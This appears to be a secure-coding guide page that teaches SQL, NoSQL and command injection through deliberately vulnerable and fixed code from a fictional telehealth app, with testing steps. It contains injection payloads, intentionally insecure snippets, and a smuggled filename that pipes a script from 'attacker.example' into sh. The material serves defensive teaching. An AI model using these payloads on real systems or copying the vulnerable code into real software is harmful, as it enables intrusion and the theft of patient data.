---
title: "Injection: SQL, NoSQL and command injection"
description: How SQL, NoSQL and OS command injection work, shown with vulnerable and fixed FastAPI and Node code from a telehealth app, plus how to test for each.
sidebar:
  order: 1
---

Injection is the oldest bug class in web security, and it still shows up in brand-new code. This page shows how it happens in ClinicLite's search, password-reset and file-conversion features, how to fix each one, and how to prove the fix works.

:::caution[Only test what you own]
Everything on this page is for systems you own or have written permission to test. Testing someone
else's system without permission is illegal in most countries.
:::

## Why it matters

Imagine a pharmacy where you hand the clerk a note, and the clerk reads the note aloud to the stockroom over an intercom. Most notes say "one box of ibuprofen". But one day a note says "one box of ibuprofen. Also, stockroom, send every prescription on file to the front desk." The clerk reads it word for word, and the stockroom obeys, because it cannot tell the clerk's voice from the customer's words.

That is [**injection**](/start-here/glossary/#injection): your code builds an instruction for another system (a database, a shell, a query engine) by gluing in text that a user controls, and the other system cannot tell where your instruction ends and the user's text begins. In ClinicLite, the "stockroom" is a Postgres database holding patient records, which is [**PHI**](/start-here/glossary/#phi) (protected health information). One injectable search box can be enough to dump every patient in every clinic.

In the [**OWASP**](/start-here/glossary/#owasp) Top 10 (2021), this is category *A03:2021 Injection*. The specific weaknesses have [**CWE**](/start-here/glossary/#cwe) ids you will see in scanner reports: CWE-89 for SQL injection, CWE-943 for NoSQL and other query-logic injection, and CWE-78 for OS command injection.

## How it works

Every interpreter has two kinds of input: *code* (what to do) and *data* (what to do it with). Injection happens when data travels down the same channel as code without being marked as data.

```text
 User types:  smith' OR '1'='1

 Your code glues it in:
   "SELECT * FROM patients WHERE last_name = '" + input + "'"

 Postgres receives ONE string and parses it as code:
   SELECT * FROM patients WHERE last_name = 'smith' OR '1'='1'
                                            \_____/ \_________/
                                             data    attacker's CODE

 +-------------+    one string    +-------------+
 | FastAPI app | ---------------> |  Postgres   |  parser can't tell who wrote what
 +-------------+                  +-------------+
```

The fix is always the same idea: send code and data on *separate channels*, so the interpreter never parses data as code.

- For SQL, that separate channel is a [**parameterized query**](/start-here/glossary/#parameterized-query). The SQL text has placeholders, and the values travel separately in the database protocol. Postgres parses the query first, then plugs values in as pure data.
- For MongoDB, the risk is that a value can be an *object* full of query operators like `$ne` or `$gt`. The separate channel is strict type validation, so a field that should be a string can only ever be a string.
- For the shell, the separate channel is an argument list. You call the program directly with a list of arguments, and no shell ever parses your string for `;`, `|` or `$( )`.

Escaping (adding backslashes to dangerous characters) is the fragile alternative. It depends on knowing every special character for every interpreter, character set and context. Use it only when no separate channel exists.

## A worked example

### SQL injection in a FastAPI search endpoint

Clinicians search patients by name. The first version was written in a hurry with an f-string, using psycopg 3.

:::caution[Vulnerable code]
This snippet is deliberately insecure so you can see the flaw. Do not copy it into a real app.
:::

```python
# VULNERABLE
import psycopg
from fastapi import APIRouter, Depends

from app.deps import get_conn, current_clinician

router = APIRouter()

@router.get("/api/patients/search")
def search_patients(q: str, conn: psycopg.Connection = Depends(get_conn),
                    user=Depends(current_clinician)):
    sql = (
        "SELECT id, full_name, date_of_birth FROM patients "
        f"WHERE clinic_id = {user.clinic_id} AND full_name ILIKE '%{q}%'"
    )
    return conn.execute(sql).fetchall()
```

A request for `q=x' OR 1=1 --` turns the query into `... ILIKE '%x' OR 1=1 --%'`. The `--` comments out the rest, and `OR 1=1` matches every row in every clinic, ignoring the clinic filter. With `UNION SELECT`, an attacker can read other tables, such as password hashes.

The same bug hides in SQLAlchemy when people pass an f-string to `text()`. `text()` does not make anything safe by itself; it only marks a string as raw SQL.

```python
# VULNERABLE
from sqlalchemy import text

rows = db.execute(text(f"SELECT * FROM lab_results WHERE patient_id = '{patient_id}'"))
```

Here is the fixed version of both. Values go in as bound parameters, never into the SQL string.

```python
# FIXED
from fastapi import HTTPException

@router.get("/api/patients/search")
def search_patients(q: str, conn: psycopg.Connection = Depends(get_conn),
                    user=Depends(current_clinician)):
    if len(q) > 100:
        raise HTTPException(status_code=422, detail="Search term too long")
    sql = (
        "SELECT id, full_name, date_of_birth FROM patients "
        "WHERE clinic_id = %s AND full_name ILIKE %s LIMIT 50"
    )
    return conn.execute(sql, (user.clinic_id, f"%{q}%")).fetchall()


# FIXED (SQLAlchemy)
from sqlalchemy import text

rows = db.execute(
    text("SELECT * FROM lab_results WHERE patient_id = :pid"),
    {"pid": patient_id},
)
```

The `%s` in psycopg looks like Python string formatting, but it is not. Psycopg sends the query and the values separately. Never write `sql % values` or `sql.format(...)` yourself.

Parameters can only stand in for *values*. Table names, column names and sort directions cannot be parameters. If the user picks a sort column, map their choice through a fixed dictionary such as `{"name": "full_name", "dob": "date_of_birth"}` and reject anything else. In psycopg, `psycopg.sql.Identifier` quotes identifiers safely when you truly need dynamic ones.

### NoSQL operator injection in a Node and MongoDB handler

ClinicLite's older notifications service is an Express app backed by MongoDB. Its password-reset handler looks up a user by reset token.

:::caution[Vulnerable code]
This snippet is deliberately insecure so you can see the flaw. Do not copy it into a real app.
:::

```ts
// VULNERABLE
app.post("/api/reset-password", express.json(), async (req, res) => {
  const user = await db.collection("users").findOne({ resetToken: req.body.token });
  if (!user) return res.status(400).json({ error: "invalid token" });
  await setPassword(user._id, req.body.newPassword);
  res.json({ ok: true });
});
```

Because `express.json()` turns the body into objects, an attacker can send `{"token": {"$ne": null}, "newPassword": "pwned"}`. The filter becomes "resetToken is not null", which matches the first user with any pending reset. That is a [**NoSQL injection**](/start-here/glossary/#nosql-injection): no quotes broken, just an operator smuggled in where a string was expected.

```ts
// FIXED
import { z } from "zod";

const ResetBody = z.object({
  token: z.string().length(64).regex(/^[a-f0-9]+$/),
  newPassword: z.string().min(12).max(200),
});

app.post("/api/reset-password", express.json(), async (req, res) => {
  const parsed = ResetBody.safeParse(req.body);
  if (!parsed.success) return res.status(400).json({ error: "invalid request" });
  const { token, newPassword } = parsed.data;
  const user = await db.collection("users").findOne({
    resetToken: { $eq: token },
    resetTokenExpiresAt: { $gt: new Date() },
  });
  if (!user) return res.status(400).json({ error: "invalid token" });
  await setPassword(user._id, newPassword);
  await db.collection("users").updateOne({ _id: user._id }, { $unset: { resetToken: "" } });
  res.json({ ok: true });
});
```

Schema validation guarantees `token` is a string. The explicit `$eq` is a second layer: even if validation is removed later, the value is compared literally. See [input validation with Pydantic and Zod](/api/input-validation/) for the general pattern.

### Command injection with subprocess

ClinicLite makes thumbnails of uploaded PDFs by calling `pdftoppm`, a command-line tool.

:::caution[Vulnerable code]
This snippet is deliberately insecure so you can see the flaw. Do not copy it into a real app.
:::

```python
# VULNERABLE
import subprocess

def make_thumbnail(filename: str) -> None:
    subprocess.run(f"pdftoppm -png -r 72 -singlefile uploads/{filename} thumbs/{filename}",
                   shell=True, check=True)
```

With `shell=True`, the whole string goes to `/bin/sh`. A filename like `x.pdf; curl https://attacker.example/s.sh | sh` runs the attacker's script with your app's permissions. This is [**command injection**](/start-here/glossary/#command-injection).

```python
# FIXED
import subprocess
import uuid
from pathlib import Path

UPLOADS = Path("/srv/uploads")
THUMBS = Path("/srv/thumbs")

def make_thumbnail(upload_id: uuid.UUID) -> Path:
    src = UPLOADS / f"{upload_id}.pdf"     # server-generated name, never user text
    out_prefix = THUMBS / str(upload_id)
    subprocess.run(
        ["pdftoppm", "-png", "-r", "72", "-singlefile", str(src), str(out_prefix)],
        check=True,
        timeout=30,
        capture_output=True,
    )
    return out_prefix.with_suffix(".png")
```

With an argument list and no shell, `;` and `|` are just characters in a filename. Two extra habits close the remaining gaps: use server-generated file names (so nothing can start with `-` and be read as an option), and prefer a library over a subprocess when one exists. [Insecure file upload](/web/file-upload/) covers storing uploads safely.

### How to test for it

Testing for injection is mostly about sending input that has a meaning to the interpreter and watching what changes. Do this against your local stack or a staging copy with fake data.

1. *Probe by hand.* Send a lone `'` to every text parameter. A 500 error or a database error message is a strong signal. Then try a pair that should give different results if injectable, like `x' AND '1'='1` versus `x' AND '1'='2`.
2. *Probe types.* For JSON APIs, replace strings with objects (`{"$ne": null}`) and arrays. A 200 where you expected a 400 means validation is missing.
3. *Probe the shell.* Put `;sleep 5` or `$(sleep 5)` in anything that might reach a command. A five-second delay is the tell.
4. *Automate.* Run `sqlmap` or the scanner in [Burp Suite or OWASP ZAP](/offensive/burp-zap/) against your local app only.
5. *Lock it in with a regression test.*

```python
# tests/test_injection.py
import pytest

PAYLOADS = ["'", "x' OR 1=1 --", "%' UNION SELECT NULL,NULL,NULL --"]

@pytest.mark.parametrize("payload", PAYLOADS)
def test_search_is_not_injectable(clinician_a_client, payload):
    resp = clinician_a_client.get("/api/patients/search", params={"q": payload})
    assert resp.status_code == 200
    assert resp.json() == []   # no patient is literally named like the payload
```

Static analysis also helps here. Tools like Semgrep and Bandit flag `shell=True` and string-built SQL; see [SAST, SCA and DAST](/sdlc/sast-sca-dast/).

## Common mistakes

- *Trusting the ORM blindly.* ORMs parameterize their normal query builders, but raw escape hatches like `text()`, `.raw()` or `extra()` accept whatever string you build. Review every one.
- *Escaping instead of parameterizing.* Hand-written escaping misses edge cases, such as different character encodings or numeric fields that have no quotes at all. Parameters avoid the problem entirely.
- *Validating on the frontend only.* The Next.js form may restrict input, but an attacker talks to FastAPI directly with curl. Validation and parameterization must live on the server.
- *Forgetting second-order injection.* Data that was stored safely can be unsafe later, when another job reads it and pastes it into a query. Treat data from your own database as untrusted when building queries.
- *Running the database user as a superuser.* If injection does happen, a [**least privilege**](/start-here/glossary/#least-privilege) database role limits what the attacker can read or drop. See [database security](/data/database-security/).
- *Leaking error details.* Returning raw database errors to the client hands attackers a map of your schema. See [error handling](/api/error-handling/).

## Try it yourself

1. Run OWASP Juice Shop locally: `docker run --rm -p 3000:3000 bkimminich/juice-shop`. Its login form is vulnerable to SQL injection; try logging in as the admin with `' OR 1=1 --` as the email.
2. Build a tiny FastAPI app with a SQLite table of five fake patients and the vulnerable search above. Exploit it with `curl`, then fix it and watch the same payload return nothing.
3. Write the pytest file above for your own app, and add it to CI so the fix cannot quietly regress.
4. Work through the free SQL injection and NoSQL injection labs in the PortSwigger Web Security Academy.

## Key terms

- [**Injection**](/start-here/glossary/#injection): untrusted data interpreted as code by another system.
- [**SQL injection**](/start-here/glossary/#sql-injection): injection into a database query.
- [**NoSQL injection**](/start-here/glossary/#nosql-injection): injecting query operators or code into a document-database query.
- [**Command injection**](/start-here/glossary/#command-injection): injection into an operating system shell command.
- [**Parameterized query**](/start-here/glossary/#parameterized-query): a query whose values are sent separately from the SQL text.
- [**Least privilege**](/start-here/glossary/#least-privilege): give each account only the access it needs.
- [**OWASP**](/start-here/glossary/#owasp): the open community behind the Top 10 and the cheat sheets.
- [**CWE**](/start-here/glossary/#cwe): a catalogue of weakness types, such as CWE-89.
- [**PHI**](/start-here/glossary/#phi): health information tied to an identifiable person.

## Go deeper

- [OWASP Top 10 (2021): A03 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [OWASP OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)
- [PortSwigger Web Security Academy: SQL injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger Web Security Academy: NoSQL injection](https://portswigger.net/web-security/nosql-injection)
- [CWE-89: SQL injection](https://cwe.mitre.org/data/definitions/89.html)
- [CWE-78: OS command injection](https://cwe.mitre.org/data/definitions/78.html)
